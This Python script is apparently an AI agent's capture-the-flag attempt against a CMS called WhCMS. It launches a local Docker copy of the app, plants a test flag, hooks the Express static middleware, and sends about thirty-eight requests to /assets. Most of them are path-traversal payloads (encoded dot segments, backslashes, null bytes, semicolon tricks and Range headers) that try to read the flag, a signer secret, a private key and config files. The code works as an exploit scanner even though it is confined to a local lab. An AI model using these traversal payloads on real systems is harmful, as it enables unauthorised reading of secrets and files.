#!/usr/bin/env python3
from __future__ import annotations

import contextlib
import http.cookiejar
import json
import os
import shutil
import socket
import sqlite3
import subprocess
import time
import urllib.error
import urllib.request
from pathlib import Path


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "static_registration_boundary_probe"
GENERATED = OUT / "generated_static_harness.js"
SRC_HARNESS = CHAL / "solve" / "attempt-codex-04" / "v8_server_real_deps_harness.js"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
RUNTIME = OUT / "runtime"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
NAME = f"whcms-codex09-static-{os.getpid()}"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # type: ignore[override]
        return None


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return env


def run(cmd: list[str], timeout: int = 90) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        cmd,
        cwd=str(CHAL),
        env=docker_env(),
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        timeout=timeout,
    )


def rel(path: Path) -> str:
    return str(path.relative_to(CHAL))


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def safe_js_patch() -> str:
    src = SRC_HARNESS.read_text(encoding="utf-8")
    src = src.replace(
        "const attempt = __dirname;",
        "const attempt = path.resolve(__dirname, '../../attempt-codex-04');\nconst probeAttempt = __dirname;",
        1,
    )
    src = src.replace(
        "const outDir = path.join(attempt, 'v8_server_real_deps_harness');",
        "const outDir = probeAttempt;",
        1,
    )
    src = src.replace(
        "const fetchLog = [];",
        "const fetchLog = [];\nconst staticLog = [];",
        1,
    )
    src = src.replace(
        "  Object.assign(wrappedExpress, realExpress);\n  return wrappedExpress;",
        """
  Object.assign(wrappedExpress, realExpress);
  const realStatic = realExpress.static;
  wrappedExpress.static = (...args) => {
    staticLog.push({
      args: args.map((x) => {
        if (typeof x === 'function') return `[fn ${x.name || '<anon>'}]`;
        if (x && typeof x === 'object') {
          try { return JSON.parse(JSON.stringify(x)); } catch (_e) { return String(x); }
        }
        return String(x);
      })
    });
    return realStatic.apply(realExpress, args);
  };
  return wrappedExpress;""",
        1,
    )
    insert = r"""
  const middlewareSummary = capturedApp && capturedApp._router ? capturedApp._router.stack.map((layer, idx) => ({
    idx,
    name: layer.name,
    route: layer.route ? {
      path: layer.route.path,
      methods: layer.route.methods,
      stack: layer.route.stack.map((st) => ({ name: st.name, handleName: st.handle && st.handle.name || "" }))
    } : null,
    regexp: layer.regexp ? String(layer.regexp) : null,
    keys: layer.keys ? layer.keys.map((k) => k && k.name) : [],
    handleName: layer.handle && layer.handle.name || "",
  })) : [];
"""
    src = src.replace(
        "  const routeSummary = capturedApp && capturedApp._router ? capturedApp._router.stack.filter((l) => l.route).map((l) => ({ path: l.route.path, methods: l.route.methods, stack: l.route.stack.length })) : [];",
        insert + "\n  const routeSummary = capturedApp && capturedApp._router ? capturedApp._router.stack.filter((l) => l.route).map((l) => ({ path: l.route.path, methods: l.route.methods, stack: l.route.stack.length })) : [];",
        1,
    )
    src = src.replace(
        "const report = { loadError, routeSummary, routeLog:",
        "const report = { loadError, routeSummary, middlewareSummary, staticLog, routeLog:",
        1,
    )
    return src


def run_bytecode_harness() -> dict:
    OUT.mkdir(parents=True, exist_ok=True)
    GENERATED.write_text(safe_js_patch(), encoding="utf-8")
    proc = run(
        [
            "docker",
            "run",
            "--rm",
            "--platform",
            "linux/amd64",
            "-v",
            f"{CHAL}:/work",
            "-w",
            "/work",
            "-e",
            "PKG_EXECPATH=PKG_INVOKE_NODEJS",
            "--entrypoint",
            "/app/bin/whcms-web",
            IMAGE,
            str(Path("/work") / GENERATED.relative_to(CHAL)),
        ],
        timeout=120,
    )
    (OUT / "harness.stdout").write_text(proc.stdout, encoding="utf-8", errors="replace")
    (OUT / "harness.stderr").write_text(proc.stderr, encoding="utf-8", errors="replace")
    report_path = OUT / "report.json"
    report = json.loads(report_path.read_text(encoding="utf-8")) if report_path.exists() else {}
    report["harness_returncode"] = proc.returncode
    report["harness_stderr_tail"] = proc.stderr[-2500:]
    return report


def prepare_runtime() -> None:
    if RUNTIME.exists():
        shutil.rmtree(RUNTIME)
    for sub in ["data", "config", "logs", "uploads", "run", "pkg-cache"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    for source_rel in [
        "data/whcms.sqlite",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / source_rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / source_rel, dst)
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        db.execute(
            "insert into posts(title, body, author, public, created_at) values(?,?,?,?,datetime('now'))",
            ("static-boundary-control", "static-boundary-body", "codex09", 1),
        )
        db.commit()
    finally:
        db.close()


def start_stack(port: int) -> subprocess.Popen[bytes]:
    script = f"""
set -euo pipefail
printf '%s\n' 'NHNC{{STATIC_BOUNDARY_LOCAL_FLAG}}' >/flag.txt
chown root:root /flag.txt
chmod 0400 /flag.txt
export APP_ROOT=/app
export DATA_DIR=/app/data
export CONFIG_DIR=/app/config
export LOG_DIR=/app/logs
export UPLOAD_DIR=/app/uploads
export DB_PATH=/app/data/whcms.sqlite
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export SIGNER_URL=http://127.0.0.1:9100
export HTTP_PORT=3000
export SIGNER_PORT=9100
export WS_SOCKET_PATH=/run/whcms/whws.sock
export PKG_NATIVE_CACHE_PATH=/work/{rel(RUNTIME / 'pkg-cache')}
mkdir -p /app/data /app/config /app/logs /app/uploads /run/whcms "$PKG_NATIVE_CACHE_PATH"
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms "$PKG_NATIVE_CACHE_PATH"
gosu whcms /app/bin/whcms-signer >/work/{rel(OUT / 'signer.stdout')} 2>/work/{rel(OUT / 'signer.stderr')} &
gosu whcms /app/bin/whws >/work/{rel(OUT / 'whws.stdout')} 2>/work/{rel(OUT / 'whws.stderr')} &
gosu whcms /app/bin/whcms-web >/work/{rel(OUT / 'web.stdout')} 2>/work/{rel(OUT / 'web.stderr')} &
wait
"""
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        NAME,
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--platform",
        "linux/amd64",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        script,
    ]
    return subprocess.Popen(
        cmd,
        cwd=str(CHAL),
        env=docker_env(),
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
    )


def request(base: str, path: str, headers: dict[str, str] | None = None) -> dict:
    opener = urllib.request.build_opener(NoRedirect, urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    req = urllib.request.Request(base + path, headers=headers or {}, method="GET")
    try:
        resp = opener.open(req, timeout=5)
    except urllib.error.HTTPError as err:
        resp = err
    except Exception as exc:
        return {"path": path, "error": repr(exc)}
    body = resp.read()
    text = body[:1200].decode("utf-8", "replace")
    markers = []
    for label, needle in {
        "local_flag": b"NHNC{STATIC_BOUNDARY_LOCAL_FLAG}",
        "login_template": b"Sign in - WhCMS",
        "sqlite": b"SQLite format 3",
        "public_key": b"WHUOV10",
        "signer_secret_hex": None,
        "readflag_source": b"fopen(\"/flag.txt\"",
        "asset_js": b"WebSocket",
        "asset_css": b".topbar",
    }.items():
        if needle and needle in body:
            markers.append(label)
    if __import__("re").search(rb"\b[0-9a-f]{64}\b", body):
        markers.append("hex64")
    return {
        "path": path,
        "status": getattr(resp, "code", None),
        "content_type": resp.headers.get("Content-Type"),
        "content_range": resp.headers.get("Content-Range"),
        "location": resp.headers.get("Location"),
        "body_len": len(body),
        "markers": sorted(set(markers)),
        "body_sample": text,
    }


def wait_ready(proc: subprocess.Popen[bytes], port: int) -> None:
    deadline = time.time() + 80
    base = f"http://127.0.0.1:{port}"
    last = None
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"container exited early rc={proc.returncode}")
        row = request(base, "/")
        last = row
        if row.get("status") == 200:
            return
        time.sleep(0.25)
    raise RuntimeError(f"HTTP did not become ready: {last}")


def live_paths() -> list[tuple[str, dict[str, str]]]:
    paths = [
        "/assets/style.css",
        "/assets/realtime.js",
        "/assets/",
        "/assets",
        "/assets/.",
        "/assets/..",
        "/assets/%2e",
        "/assets/%2e%2e",
        "/assets/../views/login.html",
        "/assets/%2e%2e/views/login.html",
        "/assets/%2e%2e%2fviews%2flogin.html",
        "/assets/..%2fviews%2flogin.html",
        "/assets/%252e%252e%252fviews%252flogin.html",
        "/assets/../../flag.txt",
        "/assets/%2e%2e/%2e%2e/flag.txt",
        "/assets/%2e%2e%2f%2e%2e%2fflag.txt",
        "/assets/..%5c..%5cflag.txt",
        "/assets/%5c..%5c..%5cflag.txt",
        "/assets//..//..//flag.txt",
        "/assets/%2fapp%2fviews%2flogin.html",
        "/assets/%2fapp%2fconfig%2fuov_public.bin",
        "/assets/;/../../flag.txt",
        "/assets/style.css/../../flag.txt",
        "/assets/style.css%00.txt",
        "/assets/style.css;",
        "/assets/style.css%3b..%2f..%2fflag.txt",
        "/assets/.env",
        "/assets/../config/uov_public.bin",
        "/assets/%2e%2e/config/uov_public.bin",
        "/assets/../run/signer_secret",
        "/assets/%2e%2e/run/signer_secret",
        "/assets/../readflag.c",
        "/assets/%2e%2e/readflag.c",
    ]
    out: list[tuple[str, dict[str, str]]] = [(p, {}) for p in paths]
    out.extend(
        [
            ("/assets/style.css", {"Range": "bytes=0-31"}),
            ("/assets/style.css", {"Range": "bytes=-64"}),
            ("/assets/style.css", {"Range": "bytes=999999-1000000"}),
            ("/assets/../views/login.html", {"Range": "bytes=0-64"}),
            ("/assets/../../flag.txt", {"Range": "bytes=0-64"}),
        ]
    )
    return out


def run_live_probe() -> dict:
    prepare_runtime()
    port = free_port()
    proc = start_stack(port)
    base = f"http://127.0.0.1:{port}"
    try:
        wait_ready(proc, port)
        rows = []
        for path, headers in live_paths():
            row = request(base, path, headers=headers)
            row["headers_sent"] = headers
            rows.append(row)
    finally:
        run(["docker", "rm", "-f", NAME], timeout=20)
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()
    return {"port": port, "rows": rows}


def main() -> int:
    if OUT.exists():
        shutil.rmtree(OUT)
    OUT.mkdir(parents=True, exist_ok=True)
    bytecode = run_bytecode_harness()
    live = run_live_probe()
    report = {"bytecode": bytecode, "live": live}
    interesting_live = [
        row
        for row in live["rows"]
        if row.get("markers")
        or row.get("status") not in (301, 302, 400, 403, 404, 416)
        or row.get("content_range")
    ]
    summary = {
        "harness_returncode": bytecode.get("harness_returncode"),
        "staticLog": bytecode.get("staticLog", []),
        "middlewareSummary": bytecode.get("middlewareSummary", []),
        "live_case_count": len(live["rows"]),
        "interesting_live": interesting_live,
        "flag_or_secret_hits": [
            row for row in live["rows"] if any(m in row.get("markers", []) for m in ["local_flag", "sqlite", "hex64", "readflag_source"])
        ],
    }
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n", encoding="utf-8")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
